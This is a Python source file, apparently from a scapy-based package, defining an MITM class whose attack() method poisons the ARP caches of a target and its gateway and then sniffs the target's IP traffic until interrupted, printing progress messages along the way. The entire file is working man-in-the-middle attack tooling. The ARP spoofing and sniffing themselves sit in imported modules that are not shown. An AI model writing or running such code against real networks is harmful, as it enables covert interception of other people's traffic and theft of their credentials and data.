from . import arpspoof
from . import packetsniff
from . import utils
from scapy.interfaces import NetworkInterface
from scapy.config import conf


# TODO: move ip forwarding into here??
class MITM:
    def __init__(
        self,
        target: str,
        gateway: str | None = None,
        iface: NetworkInterface | None = None,
    ):
        self.target = target
        self.iface = iface if iface is not None else conf.iface
        self.gateway = gateway

    def attack(self):
        gateway = self.gateway or utils.get_gateway_address(self.iface)
        spoofer = arpspoof.Spoofer(self.target, gateway, self.iface)
        # TODO: allow filter to be controlled by caller?
        sniffer = packetsniff.Sniffer(self.iface, bpf_filter=f"ip host {self.target}")
        print(
            f"starting attack... iface={self.iface.name}, target={self.target}, gateway={self.gateway}"
        )

        print("-> poisoning ARP caches ...")
        spoofer.start()

        print("-> sniffing: press Ctrl-C to stop")
        sniffer.start()

        # TODO: extract for more flexibility?
        try:
            sniffer.join()
        except KeyboardInterrupt:
            # NOTE: sniffer automatically stops since it was joined with main thread
            print("\n-> cleaning up...")
        finally:
            spoofer.stop()
            # TODO: summary?
